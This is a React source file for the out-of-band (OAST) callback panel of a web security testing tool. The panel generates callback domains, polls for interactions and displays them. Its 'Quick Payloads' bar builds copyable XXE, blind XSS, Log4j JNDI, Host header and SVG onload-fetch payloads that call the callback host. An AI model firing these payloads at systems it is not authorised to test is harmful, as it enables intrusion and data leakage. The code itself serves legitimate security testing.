import { useState, useEffect, useCallback, useMemo } from "react";
import { api, on, OASTInteraction, OASTPayloadRecord, OASTStatusView, copyText } from "../lib/api";
import { parseRawHttp } from "../lib/httpMessage";
import { notify } from "../lib/toast";
import ResizableSplit from "./ResizableSplit";
import ContextMenu, { ContextMenuItem } from "./ContextMenu";
import Icon from "./Icon";
import CheckPill from "./CheckPill";
import SelectMenu from "./SelectMenu";

export default function OASTView() {
  const [interactions, setInteractions] = useState<OASTInteraction[]>([]);
  const [currentPayload, setCurrentPayload] = useState<string>("");
  const [payloadHistory, setPayloadHistory] = useState<OASTPayloadRecord[]>([]);
  const [generating, setGenerating] = useState(false);
  const [polling, setPolling] = useState(false);
  const [copiedFormat, setCopiedFormat] = useState<string | null>(null);
  const [selected, setSelected] = useState<OASTInteraction | null>(null);
  const [detailTab, setDetailTab] = useState<"request" | "headers" | "response" | "meta">("request");
  const [status, setStatus] = useState<OASTStatusView | null>(null);
  const [configOpen, setConfigOpen] = useState(false);
  const [serverUrlInput, setServerUrlInput] = useState("oast.live");
  const [tokenInput, setTokenInput] = useState("");
  const [autoPoll, setAutoPoll] = useState(true);
  const [searchFilter, setSearchFilter] = useState("");
  const [protoFilter, setProtoFilter] = useState<"all" | "http" | "dns" | "smtp">("all");
  const [ctx, setCtx] = useState<{ x: number; y: number; item: OASTInteraction } | null>(null);
  const [localAddr, setLocalAddr] = useState("127.0.0.1:0");
  const [localDnsAddr, setLocalDnsAddr] = useState("");
  const [localStatusCode, setLocalStatusCode] = useState(200);
  const [localBody, setLocalBody] = useState("OK (VEXAR Local OAST)");
  const [localBound, setLocalBound] = useState("");

  const selectInteraction = useCallback((it: OASTInteraction | null) => {
    setSelected(it);
    if (!it) return;
    const isHttp = !it.protocol || it.protocol.toLowerCase().startsWith("http");
    setDetailTab((prev) => {
      if (prev === "headers" && !isHttp) return "request";
      if (prev === "response" && !it.rawResponse) return "request";
      return prev;
    });
  }, []);

  const updatePayload = useCallback((domain: string) => {
    setCurrentPayload(domain);
    if (domain) {
      try {
        localStorage.setItem("vexar_oast_payload", domain);
      } catch {}
    }
  }, []);

  const refreshInteractions = useCallback(async () => {
    try {
      const list = await api.oastGetInteractions();
      setInteractions(list || []);
      api.oastGetPayloads().then(setPayloadHistory).catch(() => {});
      const st = await api.oastGetStatus();
      setStatus(st);
      if (st.activePayload) {
        updatePayload(st.activePayload);
      } else {
        const saved = localStorage.getItem("vexar_oast_payload");
        if (saved) {
          setCurrentPayload((prev) => prev || saved);
        }
      }
    } catch {
      // Backend not yet ready
    }
  }, [updatePayload]);

  useEffect(() => {
    // Restore saved payload on initial mount
    const saved = localStorage.getItem("vexar_oast_payload");
    if (saved) setCurrentPayload(saved);

    void refreshInteractions();

    const unsub = on("oast:interaction", (item: OASTInteraction) => {
      setInteractions((prev) => {
        if (prev.some((x) => x.id === item.id)) return prev;
        return [item, ...prev];
      });
      notify(`OAST callback received (${(item.protocol || "DNS").toUpperCase()}) from ${item.remoteAddr || item.clientIp || "remote"}`, "info");
    });
    return unsub;
  }, [refreshInteractions]);

  const handleGenerate = async () => {
    setGenerating(true);
    try {
      const res = await api.oastGeneratePayload("manual");
      updatePayload(res.domain);
      api.oastGetPayloads().then(setPayloadHistory).catch(() => {});
      const st = await api.oastGetStatus();
      setStatus(st);
      notify("Generated new OAST callback payload", "ok");
    } catch (e: any) {
      notify("Failed to generate payload: " + String(e?.message ?? e), "error");
    } finally {
      setGenerating(false);
    }
  };

  const handlePollNow = async () => {
    setPolling(true);
    try {
      const count = await api.oastPoll();
      const list = await api.oastGetInteractions();
      setInteractions(list || []);
      api.oastGetPayloads().then(setPayloadHistory).catch(() => {});
      const st = await api.oastGetStatus();
      setStatus(st);
      notify(`Poll complete: ${count} total interaction(s) recorded.`, "ok");
    } catch (e: any) {
      notify("Poll error: " + String(e?.message ?? e), "warn");
    } finally {
      setPolling(false);
    }
  };

  const handleCopy = async (format: "raw" | "http" | "https") => {
    if (!currentPayload) return;
    let textToCopy = currentPayload;
    if (format === "http") textToCopy = `http://${currentPayload}`;
    if (format === "https") textToCopy = `https://${currentPayload}`;

    await copyText(textToCopy);
    setCopiedFormat(format);
    notify(`Copied ${format.toUpperCase()} payload to clipboard`, "ok");
    setTimeout(() => setCopiedFormat(null), 2000);
  };

  const handleCopyCheat = async (type: string, snippet: string) => {
    await copyText(snippet);
    notify(`Copied ${type} payload snippet to clipboard`, "ok");
  };

  const handleClear = async () => {
    await api.oastClear();
    setInteractions([]);
    setSelected(null);
    notify("Cleared OAST interaction log", "info");
  };

  const handleSaveConfig = async () => {
    try {
      await api.oastConfigure(serverUrlInput.trim(), tokenInput.trim(), autoPoll);
      setConfigOpen(false);
      const st = await api.oastGetStatus();
      setStatus(st);
      notify(`OAST reconfigured: ${serverUrlInput}`, "ok");
    } catch (e: any) {
      notify("Configuration error: " + String(e?.message ?? e), "error");
    }
  };

  const handleSendToRepeater = async (target: OASTInteraction | null = selected) => {
    if (!target) return;
    const proto = (target.protocol || "http").toLowerCase();
    const scheme = proto.includes("https") ? "https" : "http";
    const host = target.remoteAddr || "oast.live";
    const raw = target.rawRequest || `GET / HTTP/1.1\r\nHost: ${currentPayload || host}\r\nUser-Agent: VEXAR/1.0\r\nAccept: */*\r\n\r\n`;
    try {
      await api.repeaterNewTab(scheme, host, raw);
      notify("Sent interaction request to Repeater tab", "ok");
    } catch (e: any) {
      notify("Failed to send to Repeater: " + String(e?.message ?? e), "error");
    }
  };

  const counts = useMemo(() => {
    let http = 0;
    let dns = 0;
    let smtp = 0;
    for (const it of interactions) {
      const p = (it.protocol || "dns").toLowerCase();
      if (p.startsWith("http")) http++;
      else if (p === "dns") dns++;
      else if (p === "smtp") smtp++;
    }
    return { all: interactions.length, http, dns, smtp };
  }, [interactions]);

  const filteredInteractions = useMemo(() => {
    return interactions.filter((it) => {
      const p = (it.protocol || "dns").toLowerCase();
      if (protoFilter === "http" && !p.startsWith("http")) return false;
      if (protoFilter === "dns" && p !== "dns") return false;
      if (protoFilter === "smtp" && p !== "smtp") return false;

      if (!searchFilter) return true;
      const q = searchFilter.toLowerCase();
      const ip = (it.remoteAddr || it.clientIp || "").toLowerCase();
      const query = (it.qName || it.rawQuery || it.rawRequest || "").toLowerCase();
      const rule = (it.ruleId || it.correlationId || "").toLowerCase();
      return ip.includes(q) || query.includes(q) || rule.includes(q) || p.includes(q);
    });
  }, [interactions, protoFilter, searchFilter]);

  const parsedHttp = useMemo(() => {
    if (!selected || (selected.protocol && !selected.protocol.toLowerCase().startsWith("http"))) {
      return null;
    }
    const p = parseRawHttp(selected.rawRequest || "");
    return {
      method: p.method || "GET",
      path: p.target || "/",
      proto: p.version || "HTTP/1.1",
      headers: p.headers,
      body: p.body || "",
    };
  }, [selected]);

  const ctxMenuItems: ContextMenuItem[] = useMemo(() => {
    if (!ctx) return [];
    const it = ctx.item;
    const proto = (it.protocol || "dns").toLowerCase();
    const isHttp = proto.startsWith("http");
    const addr = it.remoteAddr || it.clientIp || "";
    const payload = it.rawRequest || it.rawQuery || `DNS ${it.qType || it.queryType || "A"} ${it.qName || ""}`;
    return [
      ...(isHttp
        ? [{
          label: "Send to Repeater",
          icon: "repeat" as const,
          onClick: () => void handleSendToRepeater(it),
        }]
        : []),
      {
        label: "Copy Query / Request",
        icon: "copy" as const,
        onClick: async () => {
          await copyText(payload);
          notify("Copied interaction payload", "ok");
        },
      },
      ...(addr
        ? [
          {
            label: "Copy Remote Address",
            onClick: async () => {
              await copyText(addr);
              notify(`Copied ${addr}`, "ok");
            },
          },
          {
            label: `Filter by ${addr}`,
            onClick: () => setSearchFilter(addr),
          },
        ]
        : []),
      ...(searchFilter
        ? [
          { separator: true } as ContextMenuItem,
          { label: "Clear Filter", onClick: () => setSearchFilter("") },
        ]
        : []),
    ];
  }, [ctx, searchFilter]);

  return (
    <div className="split-v oast-view">
      {/* Top Application Toolbar */}
      <div className="toolbar workbench-bar">
        <Icon name="radio" size={14} />
        <b>Out-of-Band (OAST)</b>
        <span className="pill mono">{status?.serverUrl || "oast.live"}</span>
        <span className="row g6 ml4">
          <span className={"status-dot mr0" + (status?.running ? " on" : "")} />
          <span className="dim">{status?.running ? "Connected, listening for callbacks" : "Idle"}</span>
        </span>
        <span className="grow" />
        <button type="button" className="primary" onClick={handleGenerate} disabled={generating}>
          <Icon name="radio" size={13} /> {generating ? "Generating..." : "Generate OAST Payload"}
        </button>
        <button type="button" onClick={handlePollNow} disabled={polling} title="Poll server immediately for new interactions">
          <Icon name="replay" size={13} /> {polling ? "Polling..." : "Poll Now"}
        </button>
        <button type="button" aria-pressed={configOpen} onClick={() => setConfigOpen(!configOpen)} title="Configure OAST server and auto-poll">
          <Icon name="settings" size={13} /> Server Config
        </button>
        <button type="button" onClick={handleClear} disabled={interactions.length === 0} title="Clear all recorded interactions">
          <Icon name="trash" size={13} /> Clear History
        </button>
      </div>

      {/* Configuration Strip */}
      {configOpen && (
        <div className="workbench-feedback col g8">
          <div className="row row-bet">
            <b>OAST / Interactsh Server Settings</b>
            <button type="button" className="btn-subtle" onClick={() => setConfigOpen(false)}>Close</button>
          </div>
          <div className="row wrap g10 ae">
            <label className="field grow">
              <span>Server Host / Domain</span>
              <input
                type="text"
                value={serverUrlInput}
                onChange={(e) => setServerUrlInput(e.target.value)}
                placeholder="oast.live or custom.domain"
              />
            </label>
            <label className="field grow">
              <span>Server Token (Optional)</span>
              <input
                type="password"
                value={tokenInput}
                onChange={(e) => setTokenInput(e.target.value)}
                placeholder="Leave blank for public servers"
              />
            </label>
            <CheckPill label="Auto-poll every 5 seconds" checked={autoPoll} onChange={setAutoPoll} />
            <button type="button" className="primary" onClick={handleSaveConfig}>Save &amp; Reconnect</button>
          </div>
          <div className="row wrap g10 ae bt pt8">
            <label className="field">
              <span>Local HTTP Listener (Air-gap)</span>
              <input type="text" className="mono" value={localAddr} onChange={(e) => setLocalAddr(e.target.value)} placeholder="127.0.0.1:0" />
            </label>
            <label className="field">
              <span>Local DNS UDP (Optional)</span>
              <input type="text" className="mono" value={localDnsAddr} onChange={(e) => setLocalDnsAddr(e.target.value)} placeholder="127.0.0.1:5353" />
            </label>
            <label className="field" style={{ width: 95 }}>
              <span>HTTP Status</span>
              <input type="number" value={localStatusCode} onChange={(e) => setLocalStatusCode(Number(e.target.value) || 200)} />
            </label>
            <label className="field grow">
              <span>Custom Responder Body</span>
              <input type="text" className="mono" value={localBody} onChange={(e) => setLocalBody(e.target.value)} />
            </label>
            {localBound ? (
              <button
                type="button"
                className="danger"
                onClick={async () => {
                  await api.stopOASTLocal();
                  setLocalBound("");
                  notify("Local OAST listener stopped.", "info");
                }}
              >
                Stop Local ({localBound})
              </button>
            ) : (
              <button
                type="button"
                onClick={async () => {
                  try {
                    const st = await api.startOASTLocal({
                      enabled: true,
                      httpAddr: localAddr,
                      dnsAddr: localDnsAddr,
                      statusCode: localStatusCode,
                      headers: { "Content-Type": "text/plain", "Access-Control-Allow-Origin": "*" },
                      body: localBody,
                    });
                    setLocalBound(st.httpAddr);
                    updatePayload(st.httpAddr);
                    notify(`Local OAST listener running on http://${st.httpAddr}/`, "ok");
                  } catch (e: any) {
                    notify(String(e?.message ?? e), "error");
                  }
                }}
              >
                Start Local Listener
              </button>
            )}
          </div>
        </div>
      )}

      {/* Callback Payload Bar */}
      <div className="oast-payload-bar col">
        <div className="row oast-domain-row">
          <span className="oast-section-label">Callback Domain</span>
          <input
            type="text"
            readOnly
            className="mono grow oast-domain-input"
            value={currentPayload || "No payload generated yet. Click 'Generate OAST Payload' above."}
          />
          {([
            ["raw", "Copy FQDN", "Copy fully qualified domain name (FQDN)"],
            ["http", "Copy http://", "Copy http:// URL"],
            ["https", "Copy https://", "Copy https:// URL"],
          ] as const).map(([fmt, label, title]) => (
            <button key={fmt} type="button" className="oast-copy-btn" disabled={!currentPayload} onClick={() => handleCopy(fmt)} title={title}>
              <Icon name={copiedFormat === fmt ? "check" : "copy"} size={14} /> {copiedFormat === fmt ? "Copied" : label}
            </button>
          ))}
        </div>

        {currentPayload && (
          <div className="oast-snippets-bar row wrap">
            <span className="oast-section-label">Quick Payloads</span>
            {([
              ["HTTP URL", `http://${currentPayload}/`],
              ["HTTPS URL", `https://${currentPayload}/`],
              ["cURL", `curl -i http://${currentPayload}/`],
              ["nslookup", `nslookup ${currentPayload}`],
              ["dig", `dig +short ${currentPayload}`],
              ["XXE Entity", `<!DOCTYPE r [<!ENTITY xxe SYSTEM "http://${currentPayload}/">]><r>&xxe;</r>`],
              ["Blind XSS", `<script src="https://${currentPayload}/x.js"></script>`],
              ["JNDI / Log4j", `\${jndi:ldap://${currentPayload}/a}`],
              ["Host Header", `X-Forwarded-Host: ${currentPayload}`],
              ["SVG Callback", `<svg xmlns="http://www.w3.org/2000/svg" onload="fetch('https://${currentPayload}/s')"/>`],
            ] as const).map(([label, snippet]) => (
              <button key={label} type="button" className="oast-snippet-btn mono" onClick={() => handleCopyCheat(label, snippet)} title={snippet}>
                <Icon name="copy" size={12} /> {label}
              </button>
            ))}
          </div>
        )}
      </div>

      {/* Main Interactions Split */}
      <ResizableSplit
        direction="vertical"
        storageKey="oast.split"
        initialSize={48}
        first={
          <div className="split-v">
            <div className="toolbar workbench-bar">
              <nav className="workbench-views" aria-label="Interaction protocol filters">
                {([
                  ["all", `All (${counts.all})`],
                  ["http", `HTTP (${counts.http})`],
                  ["dns", `DNS (${counts.dns})`],
                  ...(counts.smtp > 0 ? [["smtp", `SMTP (${counts.smtp})`] as const] : []),
                ] as const).map(([p, label]) => (
                  <button key={p} type="button" aria-pressed={protoFilter === p} onClick={() => setProtoFilter(p)}>
                    {label}
                  </button>
                ))}
              </nav>
              <span className="grow" />
              <input
                type="search"
                aria-label="Filter interactions"
                placeholder="Filter by address, domain, query, or rule"
                value={searchFilter}
                onChange={(e) => setSearchFilter(e.target.value)}
                style={{ width: 240 }}
              />
              <span className="dim mono">{filteredInteractions.length.toLocaleString()} of {interactions.length.toLocaleString()} interactions</span>
            </div>

            <div className="table-scroll-container">
              <table className="hist-table" style={{ minWidth: 640, tableLayout: "fixed" }}>
                <thead>
                  <tr>
                    <th style={{ width: 48 }}>#</th>
                    <th style={{ width: 84 }}>Type</th>
                    <th style={{ width: 150 }}>Remote Address</th>
                    <th>Query / Request</th>
                    <th style={{ width: 135 }}>Rule / Correlation</th>
                    <th style={{ width: 115 }}>Timestamp</th>
                  </tr>
                </thead>
                <tbody>
                  {filteredInteractions.length === 0 ? (
                    <tr>
                      <td colSpan={6} className="empty">
                        {interactions.length === 0
                          ? "No interactions recorded yet. Generate a payload, inject it into an outbound target, and click 'Poll Now' or wait for auto-poll."
                          : "No interactions matched the filter criteria."}
                      </td>
                    </tr>
                  ) : (
                    filteredInteractions.map((it, idx) => {
                      const isSelected = selected?.id === it.id;
                      const proto = (it.protocol || "dns").toUpperCase();
                      const isDns = proto === "DNS";
                      const isHttp = proto === "HTTP" || proto === "HTTPS";
                      const ip = it.remoteAddr || it.clientIp || "—";
                      const queryText = isDns
                        ? `${it.qType || it.queryType || "A"} ${it.qName || it.rawQuery || ""}`
                        : (it.rawRequest?.split("\r\n")[0] || `${proto} callback`);

                      return (
                        <tr
                          key={it.id || idx}
                          className={`cp${isSelected ? " sel" : ""}`}
                          onClick={() => selectInteraction(it)}
                          onContextMenu={(e) => {
                            e.preventDefault();
                            selectInteraction(it);
                            setCtx({ x: e.clientX, y: e.clientY, item: it });
                          }}
                        >
                          <td className="dim mono">{idx + 1}</td>
                          <td>
                            <span className="pill" style={{ color: isDns ? "var(--accent)" : isHttp ? "var(--ok)" : "var(--text)" }}>
                              {proto}
                            </span>
                          </td>
                          <td className="mono">{ip}</td>
                          <td className="mono sitemap-truncate">{queryText}</td>
                          <td>
                            {it.ruleId || it.correlationId ? (
                              <span className="pill">{it.ruleId || it.correlationId}</span>
                            ) : (
                              <span className="dim">—</span>
                            )}
                          </td>
                          <td className="dim">
                            {it.timestamp ? new Date(it.timestamp).toLocaleTimeString() : "—"}
                          </td>
                        </tr>
                      );
                    })
                  )}
                </tbody>
              </table>
            </div>
          </div>
        }
        second={
          selected ? (() => {
            const activeTab = (detailTab === "headers" && !parsedHttp) || (detailTab === "response" && !selected.rawResponse) ? "request" : detailTab;
            return (
            <div className="split-v">
              <div className="toolbar workbench-bar">
                <b>Interaction Details</b>
                <span className="pill">{selected.protocol?.toUpperCase()}</span>
                <span className="mono dim">{selected.remoteAddr || selected.clientIp}</span>
                <nav className="workbench-views" aria-label="Interaction detail view">
                  {parsedHttp && (
                    <button type="button" aria-pressed={activeTab === "headers"} onClick={() => setDetailTab("headers")}>
                      Overview &amp; Headers ({parsedHttp.headers.length})
                    </button>
                  )}
                  <button type="button" aria-pressed={activeTab === "request"} onClick={() => setDetailTab("request")}>
                    {parsedHttp ? "Raw Wire Request" : "Raw DNS Query"}
                  </button>
                  {selected.rawResponse && (
                    <button type="button" aria-pressed={activeTab === "response"} onClick={() => setDetailTab("response")}>
                      Server Response
                    </button>
                  )}
                  <button type="button" aria-pressed={activeTab === "meta"} onClick={() => setDetailTab("meta")}>
                    Properties
                  </button>
                </nav>
                <span className="grow" />
                {parsedHttp && (
                  <button type="button" onClick={() => void handleSendToRepeater(selected)} title="Send captured HTTP interaction to Repeater tab">
                    <Icon name="replay" size={12} /> Send to Repeater
                  </button>
                )}
                <button
                  type="button"
                  onClick={() => {
                    copyText(selected.rawRequest || selected.rawQuery || "");
                    notify("Copied raw interaction payload", "ok");
                  }}
                  title="Copy raw interaction"
                >
                  <Icon name="copy" size={12} /> Copy
                </button>
                <button type="button" onClick={() => setSelected(null)} title="Close Inspector">
                  <Icon name="x" size={12} />
                </button>
              </div>

              <div className="pane pad">
                {activeTab === "headers" && parsedHttp && (
                  <div className="col g12">
                    <div className="row settings-notice">
                      <span className="method">{parsedHttp.method}</span>
                      <span className="mono">{parsedHttp.path}</span>
                      <span className="dim mono">{parsedHttp.proto}</span>
                    </div>

                    <table className="hist-table mw0">
                      <thead>
                        <tr>
                          <th className="w220">Header Name</th>
                          <th>Header Value</th>
                        </tr>
                      </thead>
                      <tbody>
                        {parsedHttp.headers.map((h, i) => (
                          <tr key={i}>
                            <td className="mono">{h.name}</td>
                            <td className="mono ws-n wb-all">{h.value}</td>
                          </tr>
                        ))}
                      </tbody>
                    </table>

                    {parsedHttp.body && (
                      <div className="col g6">
                        <span className="dim">Request Body ({parsedHttp.body.length} bytes)</span>
                        <pre className="mono callout m0 pre-wrap">
                          {parsedHttp.body}
                        </pre>
                      </div>
                    )}
                  </div>
                )}

                {activeTab === "request" && (
                  <pre className="mono callout m0 pre-wrap oxa">
                    {selected.rawRequest || selected.rawQuery || `DNS Query Type: ${selected.qType || selected.queryType || "A"}\nQuery Name: ${selected.qName || "—"}`}
                  </pre>
                )}

                {activeTab === "response" && (
                  <pre className="mono callout m0 pre-wrap oxa">
                    {selected.rawResponse || "No response recorded."}
                  </pre>
                )}

                {activeTab === "meta" && (
                  <div className="ca-grid">
                    {([
                      ["Remote Address / Resolver", selected.remoteAddr || selected.clientIp || "—"],
                      ["Protocol Type", (selected.protocol || "DNS").toUpperCase()],
                      ["Correlation Token / Rule", selected.correlationId || selected.ruleId || "—"],
                      ["Recorded Timestamp", selected.timestamp ? new Date(selected.timestamp).toLocaleString() : "—"],
                    ] as const).map(([lbl, val]) => (
                      <div key={lbl} className="ca-field"><span className="dim">{lbl}</span><span className="mono">{val}</span></div>
                    ))}
                    {([
                      ...(selected.qName ? [["Queried Domain FQDN", selected.qName, "mono"]] : []),
                      ...(selected.decodedData ? [["Decoded DNS Subdomain Data", selected.decodedData, "mono c-acc fw6"]] : []),
                    ] as const).map(([lbl, val, cls]) => (
                      <div key={lbl} className="ca-field ca-field-wide"><span className="dim">{lbl}</span><span className={cls}>{val}</span></div>
                    ))}
                    {payloadHistory.length > 0 && (
                      <div className="ca-field ca-field-wide">
                        <span className="dim">Recent Generated Callback Domains ({payloadHistory.length})</span>
                        <SelectMenu
                          ariaLabel="Recent OAST payloads"
                          value={currentPayload}
                          className="mono"
                          options={payloadHistory.map((p) => ({
                            value: p.domain,
                            label: `${p.domain} (${p.ruleId})`,
                          }))}
                          onChange={updatePayload}
                        />
                      </div>
                    )}
                  </div>
                )}
              </div>
            </div>
            );
          })() : (
            <div className="pane pad dim" style={{ display: "grid", placeItems: "center" }}>
              Select any interaction row in the table above to inspect headers, DNS queries, and metadata.
            </div>
          )
        }
      />

      {ctx && <ContextMenu x={ctx.x} y={ctx.y} items={ctxMenuItems} onClose={() => setCtx(null)} />}
    </div>
  );
}
